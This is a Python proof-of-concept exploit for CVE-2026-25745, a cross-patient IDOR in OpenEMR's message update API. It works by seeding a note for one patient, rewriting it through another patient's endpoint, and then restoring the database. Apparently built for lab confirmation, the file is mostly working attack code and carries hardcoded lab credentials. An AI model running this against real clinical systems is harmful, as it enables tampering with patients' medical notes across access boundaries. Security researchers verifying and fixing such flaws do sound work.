#!/usr/bin/env python3
"""
CVE-2026-25745 - OpenEMR <= 8.0.0 message/note REST update IDOR (destructive; snapshot/restore)

PUT /api/patient/:pid/message/:mid -> MessageService::update() runs
`UPDATE pnotes SET ... WHERE id = :mid` with NO pid binding (on 7.0.4.x the WHERE clause is
id only; the fix adds `pid = ? AND id = ?`). So an authenticated clinical user can edit ANY
patient's note by id through a DIFFERENT patient's URL (cross-patient write, CWE-639).

Confirm (seeded throwaway note, rolled back): snapshot pnotes -> seed a victim note owned by
patient VICTIM with a known body -> PUT it through patient ATTACKER_URL's message endpoint with
a new body -> read the note back: body changed while it still belongs to VICTIM proves the
missing ownership check -> restore pnotes.

Request requirements (from knowledge of the OpenEMR API; not yet confirmed against the lab, so
the HTTP response is printed if the check fails):
  * the message routes need the user/message.write scope, not just user/patient.write
  * the message validator requires `to` and `from` in addition to body/groupname/title/status
  * update() may APPEND a formatted "(from to to) body" entry to the existing note, so the
    marker is matched as a substring rather than by equality

Default target is 8087 (7.0.4.0, <= 8.0.0), per logs/lab_targets.json.
Needs playwright (OAuth bearer helper). If the launching interpreter lacks it, the PoC re-execs
itself under one that has it: AMENDER_PYTHON if set, else the lab playwright venv.
"""
import importlib.util
import json
import os
import subprocess
import sys

PLAYWRIGHT_PYTHONS = [
    os.environ.get("AMENDER_PYTHON", ""),
    "/home/rezwan/openemr-lab/.amender-bvenv/bin/python",
]


def ensure_playwright():
    """Re-exec under an interpreter that can import playwright and requests, if this one cannot."""
    if importlib.util.find_spec("playwright") and importlib.util.find_spec("requests"):
        return
    for py in PLAYWRIGHT_PYTHONS:
        if not py or not os.access(py, os.X_OK):
            continue
        try:
            probe = subprocess.run([py, "-c", "import playwright.sync_api, requests"],
                                   capture_output=True, timeout=30)
        except (OSError, subprocess.TimeoutExpired):
            continue
        if probe.returncode == 0:
            print(f"[*] re-running under playwright interpreter: {py}", flush=True)
            os.execv(py, [py, os.path.abspath(__file__)] + sys.argv[1:])
    print("[-] environment error: no interpreter with playwright and requests found "
          f"(current: {sys.executable}). Install playwright there or set AMENDER_PYTHON.")
    sys.exit(3)


# Must run before the third-party imports below, and before any DB snapshot/seed is made.
if __name__ == "__main__":
    ensure_playwright()

sys.path.insert(0, os.path.join(os.path.dirname(os.path.abspath(__file__)), "..", "..", "src"))
import requests
requests.packages.urllib3.disable_warnings()
from oauth_login import get_bearer
import db_snapshot as dbs

VICTIM = 1001
ATTACKER_URL = 1002
MID = 900055
ORIG = "AMNDR25745-VICTIM-ORIGINAL"
NEWB = "AMNDR25745-TAMPERED-VIA-OTHER-PATIENT"
SCOPE = ("openid offline_access api:oemr user/patient.read user/patient.write "
         "user/message.read user/message.write")


def main():
    import argparse
    ap = argparse.ArgumentParser()
    # The short aliases matter: the pipeline may pass -t/-u/-P, and parse_known_args() would
    # otherwise silently drop them and fall back to the default target.
    # Default: 7.0.4.0 lab build (vulnerable); the old :8081 lab no longer exists.
    ap.add_argument("-t", "--target", default="http://localhost:8087")
    ap.add_argument("-u", "--user", default="admin")
    ap.add_argument("-P", "--password", default=os.environ.get("AMENDER_PASSWORD", "pass"))
    a, _ = ap.parse_known_args()
    # The OAuth host must match site_addr_oath, which uses 'localhost'.
    a.target = a.target.rstrip("/").replace("://127.0.0.1", "://localhost")
    port = int(a.target.rsplit(":", 1)[1].split("/")[0])
    dbc = dbs.DB_CONTAINER.get(port)
    if dbc is None:
        print(f"[-] no lab DB container registered for port {port} in logs/lab_targets.json "
              f"(known ports: {sorted(dbs.DB_CONTAINER)})")
        return 3

    def q(sql):
        return dbs._sh(dbc, "mysql -uroot -proot openemr -N -e " + dbs._q(sql)).stdout.strip()

    dbs.snapshot(port, ["pnotes"])
    try:
        q(f"DELETE FROM pnotes WHERE id={MID}")
        ins = dbs._sh(dbc, "mysql -uroot -proot openemr -e " + dbs._q(
            f"INSERT INTO pnotes (id,date,body,pid,user,groupname,title,activity,authorized,"
            f"deleted,message_status,assigned_to) VALUES ({MID},NOW(),'{ORIG}',{VICTIM},'admin',"
            f"'Default','AMNDR',1,1,0,'New','admin')"))
        before = q(f"SELECT CONCAT(pid,'|',body) FROM pnotes WHERE id={MID}")
        if before != f"{VICTIM}|{ORIG}":
            print(f"[-] seeding victim note failed: before={before!r} err={ins.stderr[:300]!r}")
            return 3

        r = get_bearer(a.target, a.user, a.password, scope=SCOPE)
        if not r["ok"]:
            print("[-] bearer failed:", r); return 3
        h = {"Authorization": "Bearer " + r["access_token"], "Content-Type": "application/json"}
        url = f"{a.target}/apis/default/api/patient/{ATTACKER_URL}/message/{MID}"
        body = {"body": NEWB, "groupname": "Default", "from": "admin", "to": "admin",
                "title": "AMNDR", "message_status": "New"}
        put = requests.put(url, headers=h, data=json.dumps(body), verify=False, timeout=30)
        after = q(f"SELECT CONCAT(pid,'|',body) FROM pnotes WHERE id={MID}")
        print(f"[proof] note id={MID} owner pid={VICTIM} before={before!r}")
        print(f"        PUT via URL pid={ATTACKER_URL} -> http {put.status_code} ; after={after!r}")
        owner, cur_body = (after.split("|", 1) + ["", ""])[:2]
        if NEWB in cur_body and owner == str(VICTIM):
            print("[+] CVE-2026-25745 CONFIRMED - patient 1001's note was edited through patient "
                  "1002's message endpoint (UPDATE pnotes WHERE id only, no pid check). Rolled back.")
            return 0
        print(f"        granted scope={r.get('scope')!r}")
        print(f"        response={put.text[:500]!r}")
        print("[-] not confirmed"); return 2
    finally:
        dbs.restore(port, ["pnotes"])


if __name__ == "__main__":
    sys.exit(main())
